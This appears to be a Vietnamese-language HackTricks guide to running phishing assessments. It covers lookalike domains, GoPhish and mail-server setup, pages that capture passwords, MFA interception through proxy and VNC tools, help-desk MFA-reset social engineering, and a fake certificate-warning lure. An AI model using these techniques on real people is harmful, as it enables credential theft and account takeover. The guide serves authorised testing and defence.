# <span class="translation-source-anchor" id="phishing-methodology"></span>Phương pháp lừa đảo phishing

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="methodology"></span>Phương pháp

1. Thu thập thông tin về nạn nhân
   1. Chọn **tên miền của nạn nhân**.
   2. Thực hiện một số hoạt động dò tìm web cơ bản, **tìm các cổng đăng nhập** mà nạn nhân sử dụng và **quyết định** cổng nào bạn sẽ **giả mạo**.
   3. Sử dụng một số kỹ thuật **OSINT** để **tìm địa chỉ email**.
2. Chuẩn bị môi trường
   1. **Mua tên miền** mà bạn sẽ dùng cho đợt đánh giá phishing
   2. **Cấu hình các bản ghi** liên quan đến dịch vụ email (SPF, DMARC, DKIM, rDNS)
   3. Cấu hình VPS với **gophish**
3. Chuẩn bị chiến dịch
   1. Chuẩn bị **mẫu email**
   2. Chuẩn bị **trang web** để đánh cắp thông tin đăng nhập
4. Khởi chạy chiến dịch!

## <span class="translation-source-anchor" id="generate-similar-domain-names-or-buy-a-trusted-domain"></span>Tạo các tên miền tương tự hoặc mua một tên miền đáng tin cậy

### <span class="translation-source-anchor" id="domain-name-variation-techniques"></span>Các kỹ thuật biến thể tên miền

- **Từ khóa**: Tên miền **chứa** một **từ khóa** quan trọng của tên miền gốc (ví dụ: zelster.com-management.com).<sup>[[1]](#references)</sup>
- **Tiểu miền có dấu gạch nối**: Thay **dấu chấm bằng dấu gạch nối** trong một tiểu miền (ví dụ: www-zelster.com).
- **TLD mới**: Dùng cùng tên miền với một **TLD mới** (ví dụ: zelster.org)
- **Ký tự đồng dạng**: **Thay thế** một chữ cái trong tên miền bằng **chữ cái trông tương tự** (ví dụ: zelfser.com).


{{#ref}}
homograph-attacks.md
{{#endref}}
- **Đảo vị trí:** **Đổi chỗ hai chữ cái** trong tên miền (ví dụ: zelsetr.com).
- **Dạng số ít/số nhiều**: Thêm hoặc bỏ chữ “s” ở cuối tên miền (ví dụ: zeltsers.com).
- **Lược bỏ**: **Bỏ đi một** chữ cái trong tên miền (ví dụ: zelser.com).
- **Lặp lại:** **Lặp lại một** chữ cái trong tên miền (ví dụ: zeltsser.com).
- **Thay thế**: Tương tự như homoglyph nhưng ít khó phát hiện hơn. Phương pháp này thay thế một chữ cái trong tên miền, có thể bằng chữ cái nằm gần chữ cái gốc trên bàn phím (ví dụ: zektser.com).
- **Thêm tên miền phụ**: Chèn một **dấu chấm** vào bên trong tên miền (ví dụ: ze.lster.com).
- **Chèn ký tự**: Phương pháp này **chèn thêm một chữ cái** vào tên miền (ví dụ: zerltser.com).
- **Thiếu dấu chấm**: Nối TLD vào tên miền (ví dụ: zelstercom.com).

**Công cụ tự động**

- [**dnstwist**](https://github.com/elceef/dnstwist)
- [**urlcrazy**](https://github.com/urbanadventurer/urlcrazy)

**Trang web**

- [https://dnstwist.it/](https://dnstwist.it)
- [https://dnstwister.report/](https://dnstwister.report)
- [https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/](https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/)

### <span class="translation-source-anchor" id="bitflipping"></span>Đảo bit

Có **khả năng một số bit được lưu trữ hoặc đang truyền tải có thể tự động bị đảo** do nhiều yếu tố như bão Mặt Trời, tia vũ trụ hoặc lỗi phần cứng.

Khi khái niệm này được **áp dụng cho các yêu cầu DNS**, có thể **tên miền mà máy chủ DNS nhận được** không giống với tên miền được yêu cầu ban đầu.

Ví dụ, việc thay đổi một bit trong tên miền "windows.com" có thể biến nó thành "windnws.com."

Kẻ tấn công có thể **lợi dụng điều này bằng cách đăng ký nhiều tên miền bị đảo bit** tương tự tên miền của nạn nhân. Mục đích của chúng là chuyển hướng người dùng hợp pháp đến cơ sở hạ tầng của chúng.

Để biết thêm thông tin, hãy đọc [https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/).<sup>[[10]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="buy-a-trusted-domain"></span>Mua một tên miền đáng tin cậy

Bạn có thể tìm kiếm một tên miền hết hạn có thể sử dụng tại [https://www.expireddomains.net/](https://www.expireddomains.net).\
Để đảm bảo tên miền hết hạn bạn định mua **đã có SEO tốt** , bạn có thể tìm xem tên miền đó được phân loại như thế nào trên:

- [http://www.fortiguard.com/webfilter](http://www.fortiguard.com/webfilter)
- [https://urlfiltering.paloaltonetworks.com/query/](https://urlfiltering.paloaltonetworks.com/query/)

## <span class="translation-source-anchor" id="discovering-emails"></span>Tìm địa chỉ email

- [https://github.com/laramies/theHarvester](https://github.com/laramies/theHarvester) (miễn phí 100%)
- [https://phonebook.cz/](https://phonebook.cz) (miễn phí 100%)
- [https://maildb.io/](https://maildb.io)
- [https://hunter.io/](https://hunter.io)
- [https://anymailfinder.com/](https://anymailfinder.com)

Để **tìm thêm** địa chỉ email hợp lệ hoặc **xác minh các địa chỉ** bạn đã tìm thấy, bạn có thể kiểm tra xem mình có thể brute-force máy chủ SMTP của nạn nhân hay không. [Tìm hiểu cách xác minh/tìm địa chỉ email tại đây](../../network-services-pentesting/pentesting-smtp/index.html#username-bruteforce-enumeration).\
Ngoài ra, đừng quên rằng nếu người dùng sử dụng **bất kỳ cổng web nào để truy cập email**, bạn có thể kiểm tra xem cổng đó có dễ bị **brute-force tên người dùng** hay không, và khai thác lỗ hổng nếu có thể.

## <span class="translation-source-anchor" id="configuring-gophish"></span>Cấu hình GoPhish

### <span class="translation-source-anchor" id="installation"></span>Cài đặt

Bạn có thể tải xuống từ [https://github.com/gophish/gophish/releases/tag/v0.11.0](https://github.com/gophish/gophish/releases/tag/v0.11.0)

Tải xuống và giải nén vào `/opt/gophish`, sau đó chạy `/opt/gophish/gophish`\
Kết quả đầu ra sẽ cung cấp cho bạn mật khẩu của người dùng quản trị trên cổng 3333. Vì vậy, hãy truy cập cổng đó và dùng thông tin đăng nhập này để đổi mật khẩu quản trị. Bạn có thể cần chuyển tiếp cổng đó về máy cục bộ:

```bash
ssh -L 3333:127.0.0.1:3333 <user>@<ip>
```

### <span class="translation-source-anchor" id="configuration"></span>Cấu hình

**Cấu hình chứng chỉ TLS**

Trước bước này, bạn cần **mua tên miền** mà mình định sử dụng và tên miền đó phải **trỏ** đến **địa chỉ IP của VPS** nơi bạn đang cấu hình **gophish**.

```bash
DOMAIN="<domain>"
wget https://dl.eff.org/certbot-auto
chmod +x certbot-auto
sudo apt install snapd
sudo snap install core
sudo snap refresh core
sudo apt-get remove certbot
sudo snap install --classic certbot
sudo ln -s /snap/bin/certbot /usr/bin/certbot
certbot certonly --standalone -d "$DOMAIN"
mkdir /opt/gophish/ssl_keys
cp "/etc/letsencrypt/live/$DOMAIN/privkey.pem" /opt/gophish/ssl_keys/key.pem
cp "/etc/letsencrypt/live/$DOMAIN/fullchain.pem" /opt/gophish/ssl_keys/key.crt​
```

**Cấu hình thư**

Bắt đầu cài đặt: `apt-get install postfix`

Sau đó thêm tên miền vào các tệp sau:

- `/etc/postfix/virtual_domains`
- `/etc/postfix/transport`
- `/etc/postfix/virtual_regexp`

Đồng thời thay đổi các biến này trong `/etc/postfix/main.cf`:

`myhostname = <domain>`\
`mydestination = $myhostname, <domain>, localhost.com, localhost`

Cuối cùng, sửa các tệp **`/etc/hostname`** và **`/etc/mailname`** thành tên miền của bạn, rồi **khởi động lại VPS.**

Bây giờ, tạo một **bản ghi DNS A** của `mail.<domain>` trỏ đến **địa chỉ IP** của VPS và một **bản ghi DNS MX** trỏ đến `mail.<domain>`

Bây giờ hãy thử gửi email:

```bash
apt install mailutils
echo "This is the body of the email" | mail -s "This is the subject line" test@email.com
```

**Cấu hình Gophish**

Dừng Gophish rồi cấu hình chương trình.\
Sửa `/opt/gophish/config.json` như sau (lưu ý dùng https):

```bash
{
        "admin_server": {
                "listen_url": "127.0.0.1:3333",
                "use_tls": true,
                "cert_path": "gophish_admin.crt",
                "key_path": "gophish_admin.key"
        },
        "phish_server": {
                "listen_url": "0.0.0.0:443",
                "use_tls": true,
                "cert_path": "/opt/gophish/ssl_keys/key.crt",
                "key_path": "/opt/gophish/ssl_keys/key.pem"
        },
        "db_name": "sqlite3",
        "db_path": "gophish.db",
        "migrations_prefix": "db/db_",
        "contact_address": "",
        "logging": {
                "filename": "",
                "level": ""
        }
}
```

**Cấu hình dịch vụ Gophish**

Để tạo dịch vụ Gophish nhằm tự động khởi động và có thể quản lý dưới dạng dịch vụ, bạn có thể tạo tệp `/etc/init.d/gophish` với nội dung sau:

```bash
#!/bin/bash
# /etc/init.d/gophish
# initialization file for stop/start of gophish application server
#
# chkconfig: - 64 36
# description: stops/starts gophish application server
# processname:gophish
# config:/opt/gophish/config.json
# From https://github.com/gophish/gophish/issues/586

# define script variables

processName=Gophish
process=gophish
appDirectory=/opt/gophish
logfile=/var/log/gophish/gophish.log
errfile=/var/log/gophish/gophish.error

start() {
    echo 'Starting '${processName}'...'
    cd ${appDirectory}
    nohup ./$process >>$logfile 2>>$errfile &
    sleep 1
}

stop() {
    echo 'Stopping '${processName}'...'
    pid=$(/bin/pidof ${process})
    kill ${pid}
    sleep 1
}

status() {
    pid=$(/bin/pidof ${process})
    if [["$pid" != ""| "$pid" != "" ]]; then
        echo ${processName}' is running...'
    else
        echo ${processName}' is not running...'
    fi
}

case $1 in
    start|stop|status) "$1" ;;
esac
```

Hoàn tất cấu hình dịch vụ và kiểm tra bằng cách chạy:

```bash
mkdir /var/log/gophish
chmod +x /etc/init.d/gophish
update-rc.d gophish defaults
#Check the service
service gophish start
service gophish status
ss -l | grep "3333\|443"
service gophish stop
```

## <span class="translation-source-anchor" id="configuring-mail-server-and-domain"></span>Cấu hình máy chủ thư và tên miền

### <span class="translation-source-anchor" id="wait--be-legit"></span>Chờ đợi và tạo độ tin cậy

Tên miền càng cũ thì khả năng bị đánh dấu là thư rác càng thấp. Vì vậy, bạn nên chờ càng lâu càng tốt (ít nhất 1 tuần) trước khi đánh giá lừa đảo. Ngoài ra, nếu bạn đăng một trang về lĩnh vực có uy tín thì danh tiếng đạt được sẽ tốt hơn.

Lưu ý rằng dù phải chờ một tuần, bạn vẫn có thể hoàn tất cấu hình mọi thứ ngay bây giờ.

### <span class="translation-source-anchor" id="configure-reverse-dns-rdns-record"></span>Cấu hình bản ghi Reverse DNS (rDNS)

Thiết lập bản ghi rDNS (PTR) để phân giải địa chỉ IP của VPS thành tên miền.

### <span class="translation-source-anchor" id="sender-policy-framework-spf-record"></span>Bản ghi Sender Policy Framework (SPF)

Bạn phải **cấu hình bản ghi SPF cho tên miền mới**. Nếu bạn không biết bản ghi SPF là gì, hãy [**đọc trang này**](../../network-services-pentesting/pentesting-smtp/index.html#spf).

Bạn có thể dùng [https://www.spfwizard.net/](https://www.spfwizard.net) để tạo chính sách SPF (sử dụng IP của máy chủ VPS).

![Biểu mẫu SPF Wizard để tạo bản ghi SPF cho tên miền lừa đảo](<../../images/image (1037).png>)

Đây là nội dung cần đặt trong bản ghi TXT của tên miền:

```bash
v=spf1 mx a ip4:ip.ip.ip.ip ?all
```

### <span class="translation-source-anchor" id="domain-based-message-authentication-reporting--conformance-dmarc-record"></span>Bản ghi DMARC (Domain-based Message Authentication, Reporting & Conformance)

Bạn phải **cấu hình bản ghi DMARC cho tên miền mới**. Nếu bạn không biết bản ghi DMARC là gì, hãy [**đọc trang này**](../../network-services-pentesting/pentesting-smtp/index.html#dmarc).

Bạn cần tạo một bản ghi DNS TXT mới trỏ đến tên máy chủ `_dmarc.<domain>` với nội dung sau:

```bash
v=DMARC1; p=none
```

### <span class="translation-source-anchor" id="domainkeys-identified-mail-dkim"></span>Thư được xác thực bằng khóa miền (DKIM)

Bạn phải **cấu hình DKIM cho tên miền mới**. Nếu bạn không biết bản ghi DKIM là gì, hãy [**đọc trang này**](../../network-services-pentesting/pentesting-smtp/index.html#dkim).

Hướng dẫn này dựa trên: [https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy).<sup>[[5]](#references)</sup>

> [!TIP]
> Bạn cần nối hai giá trị B64 do khóa DKIM tạo ra:
>
> ```
> v=DKIM1; h=sha256; k=rsa; p=MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA0wPibdqPtzYk81njjQCrChIcHzxOp8a1wjbsoNtka2X9QXCZs+iXkvw++QsWDtdYu3q0Ofnr0Yd/TmG/Y2bBGoEgeE+YTUG2aEgw8Xx42NLJq2D1pB2lRQPW4IxefROnXu5HfKSm7dyzML1gZ1U0pR5X4IZCH0wOPhIq326QjxJZm79E1nTh3xj" "Y9N/Dt3+fVnIbMupzXE216TdFuifKM6Tl6O/axNsbswMS1TH812euno8xRpsdXJzFlB9q3VbMkVWig4P538mHolGzudEBg563vv66U8D7uuzGYxYT4WS8NVm3QBMg0QKPWZaKp+bADLkOSB9J2nUpk4Aj9KB5swIDAQAB
> ```

### <span class="translation-source-anchor" id="test-your-email-configuration-score"></span>Kiểm tra điểm cấu hình email của bạn

Bạn có thể thực hiện việc đó bằng [https://www.mail-tester.com/](https://www.mail-tester.com)\
Chỉ cần truy cập trang và gửi email đến địa chỉ họ cung cấp:

```bash
echo "This is the body of the email" | mail -s "This is the subject line" test-iimosa79z@srv1.mail-tester.com
```

Bạn cũng có thể **kiểm tra cấu hình email** bằng cách gửi email đến `check-auth@verifier.port25.com` và **đọc phản hồi** (để làm việc này, bạn cần **mở** cổng **25** và xem phản hồi trong tệp _/var/mail/root_ nếu bạn gửi email với tư cách root).\
Hãy kiểm tra để đảm bảo bạn vượt qua tất cả các bài kiểm tra:

```bash
==========================================================
Summary of Results
==========================================================
SPF check:          pass
DomainKeys check:   neutral
DKIM check:         pass
Sender-ID check:    pass
SpamAssassin check: ham
```

Bạn cũng có thể gửi **thư đến một tài khoản Gmail do bạn kiểm soát**, rồi kiểm tra **tiêu đề email** trong hộp thư đến Gmail của mình; `dkim=pass` sẽ xuất hiện trong trường tiêu đề `Authentication-Results`.

```
Authentication-Results: mx.google.com;
       spf=pass (google.com: domain of contact@example.com designates --- as permitted sender) smtp.mail=contact@example.com;
       dkim=pass header.i=@example.com;
```

### <span class="translation-source-anchor" id="removing-from-spamhouse-blacklist"></span>Gỡ khỏi danh sách đen Spamhouse

Trang [www.mail-tester.com](https://www.mail-tester.com) có thể cho bạn biết tên miền của bạn có bị Spamhouse chặn hay không. Bạn có thể yêu cầu gỡ tên miền/IP của mình tại: ​[https://www.spamhaus.org/lookup/](https://www.spamhaus.org/lookup/)

### <span class="translation-source-anchor" id="removing-from-microsoft-blacklist"></span>Gỡ khỏi danh sách đen của Microsoft

​​Bạn có thể yêu cầu gỡ tên miền/IP của mình tại [https://sender.office.com/](https://sender.office.com).

## <span class="translation-source-anchor" id="create--launch-gophish-campaign"></span>Tạo và khởi chạy chiến dịch GoPhish

### <span class="translation-source-anchor" id="sending-profile"></span>Hồ sơ gửi thư

- Đặt một **tên để nhận diện** hồ sơ người gửi
- Quyết định bạn sẽ gửi email lừa đảo từ tài khoản nào. Gợi ý: _noreply, support, servicedesk, salesforce..._
- Bạn có thể để trống tên người dùng và mật khẩu, nhưng nhớ chọn Ignore Certificate Errors

![Tạo và khởi chạy chiến dịch GoPhish - Hồ sơ gửi: Bạn có thể để trống tên người dùng và mật khẩu, nhưng nhớ chọn Ignore Certificate Errors](<../../images/image (253) (1) (2) (1) (1) (2) (2) (3) (3) (5) (3) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (10) (15) (2).png>)

> [!TIP]
> Bạn nên dùng chức năng "**Send Test Email**" để kiểm tra xem mọi thứ có hoạt động bình thường không.\
> Tôi khuyên bạn nên **gửi email thử nghiệm đến các địa chỉ email dùng một lần** để tránh bị đưa vào danh sách đen khi thử nghiệm.

### <span class="translation-source-anchor" id="email-template"></span>Mẫu email

- Đặt **tên để nhận diện** mẫu
- Sau đó viết **tiêu đề** (không cần gì lạ, chỉ cần nội dung bạn có thể mong đợi đọc trong một email thông thường)
- Đảm bảo bạn đã chọn "**Add Tracking Image**"
- Viết **mẫu email** (bạn có thể dùng các biến như trong ví dụ sau):

```html
<html>
<head>
    <title></title>
</head>
<body>
<p class="MsoNormal"><span style="font-size:10.0pt;font-family:&quot;Verdana&quot;,sans-serif;color:black">Dear {{.FirstName}} {{.LastName}},</span></p>
<br />
Note: We require all user to login an a very suspicios page before the end of the week, thanks!<br />
<br />
Regards,</span></p>

WRITE HERE SOME SIGNATURE OF SOMEONE FROM THE COMPANY

<p>{{.Tracker}}</p>
</body>
</html>
```

Lưu ý rằng **để tăng độ tin cậy của email**, bạn nên dùng chữ ký từ một email của khách hàng. Một số gợi ý:

- Gửi email đến một **địa chỉ không tồn tại** và kiểm tra xem thư trả lời có chữ ký nào không.
- Tìm **các địa chỉ email công khai** như info@ex.com, press@ex.com hoặc public@ex.com, gửi email cho họ và chờ phản hồi.
- Thử liên hệ với **một địa chỉ email hợp lệ đã tìm được** và chờ phản hồi

![Hồ sơ gửi - Mẫu email: Thử liên hệ với một địa chỉ email hợp lệ đã tìm được và chờ phản hồi](<../../images/image (80).png>)

> [!TIP]
> Mẫu email cũng cho phép **đính kèm tệp để gửi**. Nếu bạn cũng muốn đánh cắp các thử thách NTLM bằng một số tệp/tài liệu được tạo đặc biệt, [hãy đọc trang này](../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md).

### <span class="translation-source-anchor" id="landing-page"></span>Trang đích

- Viết **tên**
- **Viết mã HTML** của trang web. Lưu ý rằng bạn có thể **nhập** các trang web.
- Chọn **Capture Submitted Data** và **Capture Passwords**
- Thiết lập **chuyển hướng**

![Mẫu email - Trang đích: Chọn Capture Submitted Data và Capture Passwords](<../../images/image (826).png>)

> [!TIP]
> Thông thường, bạn sẽ cần chỉnh sửa mã HTML của trang và thử nghiệm cục bộ (có thể dùng máy chủ Apache) **cho đến khi hài lòng với kết quả.** Sau đó, nhập mã HTML đó vào ô.\
> Lưu ý rằng nếu cần **dùng một số tài nguyên tĩnh** cho HTML (chẳng hạn như các trang CSS và JS), bạn có thể lưu chúng trong _**/opt/gophish/static/endpoint**_ và sau đó truy cập chúng từ _**/static/\<filename>**_

> [!TIP]
> Để chuyển hướng, bạn có thể **chuyển hướng người dùng đến trang web chính thức của nạn nhân** , hoặc chuyển hướng họ đến _/static/migration.html_ chẳng hạn, đặt **vòng quay tải (**[**https://loading.io/**](https://loading.io)**) trong 5 giây rồi thông báo rằng quá trình đã thành công**.

### <span class="translation-source-anchor" id="users--groups"></span>Người dùng & Nhóm

- Đặt tên
- **Nhập dữ liệu** (lưu ý rằng để dùng mẫu cho ví dụ, bạn cần họ, tên và địa chỉ email của từng người dùng)

![Trang đích - Người dùng & Nhóm: Nhập dữ liệu (lưu ý rằng để dùng mẫu cho ví dụ, bạn cần họ, tên và địa chỉ email của từng người dùng)](<../../images/image (163).png>)

### <span class="translation-source-anchor" id="campaign"></span>Chiến dịch

Cuối cùng, tạo chiến dịch bằng cách chọn tên, mẫu email, trang đích, URL, hồ sơ gửi và nhóm. Lưu ý rằng URL sẽ là liên kết được gửi cho các nạn nhân

Lưu ý rằng **Hồ sơ gửi cho phép gửi email thử nghiệm để xem email lừa đảo cuối cùng sẽ trông như thế nào**:

![Người dùng & Nhóm - Chiến dịch: Lưu ý rằng Hồ sơ gửi cho phép gửi email thử nghiệm để xem email lừa đảo cuối cùng sẽ trông như thế nào](<../../images/image (192).png>)

Khi mọi thứ đã sẵn sàng, chỉ cần khởi chạy chiến dịch!

## <span class="translation-source-anchor" id="website-cloning"></span>Sao chép trang web

Nếu vì bất kỳ lý do nào bạn muốn sao chép trang web, hãy xem trang sau:


{{#ref}}
clone-a-website.md
{{#endref}}

## <span class="translation-source-anchor" id="c2-gated-certificate-repair-lure-on-a-compromised-site"></span>Mồi nhử sửa chứng chỉ do C2 kiểm soát trên một trang web bị xâm nhập

JavaScript được chèn vào một trang web hợp pháp có thể giới hạn mồi nhử kiểu watering-hole cho khách truy cập dùng Windows và máy chủ dự định nhắm tới, rồi thăm dò một điểm cuối của người điều hành trước khi thay thế trang. Trong một luồng đã quan sát, `GET /image-check?t=<datetime>` cho phép máy chủ chọn khách truy cập theo IP và vị trí địa lý: **HTTP 200 giữ nguyên trang thật**, còn khi không có phản hồi, một cảnh báo chứng chỉ Chrome giả được bản địa hóa sẽ thay thế trang. Đây là thao tác thay trang ở phía máy khách, không phải lỗi TLS của trình duyệt; nhánh C2 không khả dụng chính là mồi nhử, vì vậy kiểm tra thất bại không khiến trang được giữ nguyên.<sup>[[16]](#references)</sup>

Nút **Cài đặt chứng chỉ** trong cảnh báo gửi `POST /report-url` kèm JSON chứa `window.location.href` và bắt đầu tải xuống một tệp MSI. Trình cài đặt vẫn yêu cầu người dùng chạy nó. Sau khi thực thi, cửa hậu gửi `/register-ip`; sau đó, máy chủ có thể trả về phản hồi trang bình thường trong những lần truy cập tiếp theo vào máy chủ đó. Ba yêu cầu giúp phân biệt việc chọn khách truy cập, một cú nhấp chuột và việc thực thi; chỉ tải xuống không chứng minh rằng trình cài đặt đã chạy.<sup>[[16]](#references)</sup>

## <span class="translation-source-anchor" id="backdoored-documents--files"></span>Tài liệu & Tệp cài cửa hậu

Trong một số đợt đánh giá lừa đảo (chủ yếu dành cho Đội Đỏ), bạn cũng sẽ muốn **gửi các tệp có chứa một dạng cửa hậu nào đó** (có thể là C2 hoặc chỉ là thứ gì đó kích hoạt xác thực).\
Hãy xem trang sau để biết một số ví dụ:


{{#ref}}
phishing-documents.md
{{#endref}}

## <span class="translation-source-anchor" id="phishing-mfa"></span>Lừa đảo MFA

### <span class="translation-source-anchor" id="via-proxy-mitm"></span>Qua proxy MitM

Cuộc tấn công trước đó khá tinh vi vì bạn giả mạo một trang web thật và thu thập thông tin do người dùng nhập vào. Đáng tiếc là nếu người dùng nhập sai mật khẩu hoặc ứng dụng bạn giả mạo được cấu hình xác thực hai yếu tố, **thông tin này sẽ không giúp bạn mạo danh người dùng bị lừa**.

Đây là lúc những công cụ như [**evilginx2**](https://github.com/kgretzky/evilginx2), [**CredSniper**](https://github.com/ustayready/CredSniper) và [**muraena**](https://github.com/muraenateam/muraena) trở nên hữu ích. Công cụ này cho phép bạn tạo một cuộc tấn công kiểu MitM. Về cơ bản, cuộc tấn công diễn ra như sau:

1. Bạn **giả mạo biểu mẫu đăng nhập** của trang web thật.
2. Người dùng **gửi** **thông tin xác thực** của họ đến trang giả mạo của bạn, rồi công cụ gửi thông tin đó đến trang web thật, **kiểm tra xem thông tin xác thực có hợp lệ hay không**.
3. Nếu tài khoản được cấu hình **2FA**, trang MitM sẽ yêu cầu mã đó; khi **người dùng nhập** mã, công cụ sẽ gửi mã đến trang web thật.
4. Sau khi người dùng xác thực thành công, bạn (với tư cách kẻ tấn công) sẽ **thu thập được thông tin xác thực, mã 2FA, cookie và mọi thông tin** từ tất cả các tương tác trong khi công cụ đang thực hiện MitM.

### <span class="translation-source-anchor" id="via-vnc"></span>Qua VNC

Nếu thay vì **đưa nạn nhân đến một trang độc hại** có giao diện giống trang gốc, bạn đưa họ vào một **phiên VNC với trình duyệt kết nối đến trang web thật** thì sao? Bạn sẽ có thể theo dõi những gì họ làm, đánh cắp mật khẩu, mã MFA được sử dụng, cookie...\
Bạn có thể làm điều này bằng [**EvilnVNC**](https://github.com/JoelGMSec/EvilnoVNC).<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="detecting-the-detection"></span>Phát hiện việc bị phát hiện

Rõ ràng, một trong những cách tốt nhất để biết liệu bạn có bị phát hiện hay chưa là **tìm kiếm tên miền của bạn trong các danh sách đen**. Nếu tên miền xuất hiện trong danh sách, thì bằng cách nào đó tên miền của bạn đã bị đánh dấu là đáng ngờ.\
Một cách dễ dàng để kiểm tra xem tên miền của bạn có xuất hiện trong danh sách đen nào không là sử dụng [https://malwareworld.com/](https://malwareworld.com)

Tuy nhiên, còn có những cách khác để biết liệu nạn nhân có đang **chủ động tìm kiếm hoạt động lừa đảo đáng ngờ ngoài thực tế** như được giải thích trong:


{{#ref}}
detecting-phising.md
{{#endref}}

Bạn có thể **mua một tên miền có tên rất giống** với tên miền của nạn nhân **và/hoặc tạo chứng chỉ** cho một **tên miền phụ** thuộc tên miền do bạn kiểm soát, **có chứa** **từ khóa** trong tên miền của nạn nhân. Nếu **nạn nhân** thực hiện bất kỳ **tương tác DNS hoặc HTTP** nào với chúng, bạn sẽ biết rằng **họ đang chủ động tìm kiếm** các tên miền đáng ngờ và bạn cần phải thật kín đáo.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="evaluate-the-phishing"></span>Đánh giá email lừa đảo

Dùng [**Phishious** ](https://github.com/Rices/Phishious)để đánh giá xem email của bạn sẽ vào thư mục thư rác, bị chặn hay gửi thành công.

## <span class="translation-source-anchor" id="high-touch-identity-compromise-help-desk-mfa-reset"></span>Xâm phạm danh tính cần tương tác trực tiếp (đặt lại MFA qua bộ phận hỗ trợ)

Các nhóm xâm nhập hiện đại ngày càng bỏ qua hoàn toàn các chiêu dụ qua email và **nhắm trực tiếp vào quy trình hỗ trợ dịch vụ/khôi phục danh tính** để vô hiệu hóa MFA.  Cuộc tấn công hoàn toàn theo kiểu “tận dụng công cụ sẵn có”: khi đã chiếm được thông tin đăng nhập hợp lệ, kẻ vận hành sẽ di chuyển ngang bằng các công cụ quản trị tích hợp sẵn – không cần phần mềm độc hại.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="attack-flow"></span>Luồng tấn công
1. Thu thập thông tin về nạn nhân 
   * Thu thập thông tin cá nhân và thông tin doanh nghiệp từ LinkedIn, các vụ rò rỉ dữ liệu, GitHub công khai, v.v.  
   * Xác định các danh tính có giá trị cao (lãnh đạo, nhân viên CNTT, tài chính) và tìm hiểu **quy trình chính xác của bộ phận hỗ trợ** để đặt lại mật khẩu/MFA.
2. Tấn công kỹ nghệ xã hội theo thời gian thực  
   * Gọi điện, liên hệ qua Teams hoặc trò chuyện với bộ phận hỗ trợ, giả danh mục tiêu (thường bằng **giả mạo ID người gọi** hoặc **giọng nói nhân bản**).  
   * Cung cấp thông tin nhận dạng cá nhân (PII) đã thu thập trước đó để vượt qua bước xác minh dựa trên kiến thức.  
   * Thuyết phục nhân viên hỗ trợ **đặt lại bí mật MFA** hoặc thực hiện **hoán đổi SIM** trên số di động đã đăng ký.
3. Các hành động ngay sau khi có quyền truy cập (≤60 phút trong các trường hợp thực tế)  
   * Thiết lập chỗ đứng ban đầu thông qua bất kỳ cổng SSO web nào.  
   * Liệt kê AD/AzureAD bằng các công cụ tích hợp sẵn (không thả tệp nhị phân):
     ```powershell
     # list directory groups & privileged roles
     Get-ADGroup -Filter * -Properties Members | ?{$_.Members -match $env:USERNAME}

     # AzureAD / Graph – list directory roles
     Get-MgDirectoryRole | ft DisplayName,Id

     # Enumerate devices the account can login to
     Get-MgUserRegisteredDevice -UserId <user@corp.local>
     ```
   * Di chuyển ngang bằng **WMI**, **PsExec** hoặc các tác nhân **RMM** hợp pháp đã được đưa vào danh sách cho phép trong môi trường.

### <span class="translation-source-anchor" id="detection--mitigation"></span>Phát hiện và giảm thiểu
* Hãy xem việc khôi phục danh tính qua bộ phận hỗ trợ là một **thao tác đặc quyền** – yêu cầu xác thực tăng cường và phê duyệt của quản lý.
* Triển khai các quy tắc **Phát hiện và ứng phó mối đe dọa danh tính (ITDR)** / **UEBA** để cảnh báo về:  
  * Phương thức MFA thay đổi + xác thực từ thiết bị / vị trí địa lý mới.  
  * Cùng một tài khoản được nâng quyền ngay lập tức (người dùng → quản trị viên).  
* Ghi âm các cuộc gọi đến bộ phận hỗ trợ và yêu cầu **gọi lại số điện thoại đã đăng ký** trước khi thực hiện bất kỳ thao tác đặt lại nào.
* Triển khai **quyền truy cập đúng lúc (JIT) / quyền truy cập đặc quyền** để các tài khoản vừa được đặt lại **không** tự động kế thừa mã thông báo có đặc quyền cao.

---

## <span class="translation-source-anchor" id="at-scale-deception--seo-poisoning--clickfix-campaigns"></span>Đánh lừa trên quy mô lớn – đầu độc SEO và chiến dịch “ClickFix”
Các nhóm tội phạm phổ thông bù đắp chi phí cho hoạt động tấn công nhắm mục tiêu cao bằng các cuộc tấn công hàng loạt, biến **công cụ tìm kiếm và mạng quảng cáo thành kênh phát tán**.<sup>[[6]](#references)</sup>

1. **Đầu độc SEO / quảng cáo độc hại** đẩy một kết quả giả mạo như `chromium-update[.]site` lên đầu quảng cáo tìm kiếm.
2. Nạn nhân tải xuống một **trình tải giai đoạn đầu** nhỏ (thường là JS/HTA/ISO). Ví dụ được Unit 42 phát hiện:
   * `RedLine stealer`
   * `Lumma stealer`
   * `Lampion Trojan`
3. Trình tải đánh cắp cookie trình duyệt và cơ sở dữ liệu thông tin xác thực, sau đó tải về một **trình tải ngầm** để quyết định – *theo thời gian thực* – có triển khai:
   * RAT (ví dụ: AsyncRAT, RustDesk)
   * mã độc tống tiền / mã độc xóa dữ liệu
   * thành phần duy trì sự hiện diện (khóa Run trong registry + tác vụ đã lên lịch)

### <span class="translation-source-anchor" id="hardening-tips"></span>Mẹo tăng cường bảo mật
* Chặn các miền mới đăng ký và thực thi **lọc DNS / URL nâng cao** trên cả *quảng cáo tìm kiếm* lẫn email.
* Giới hạn cài đặt phần mềm ở các gói MSI có chữ ký / từ Store; dùng chính sách để cấm thực thi `HTA`, `ISO`, `VBS`.
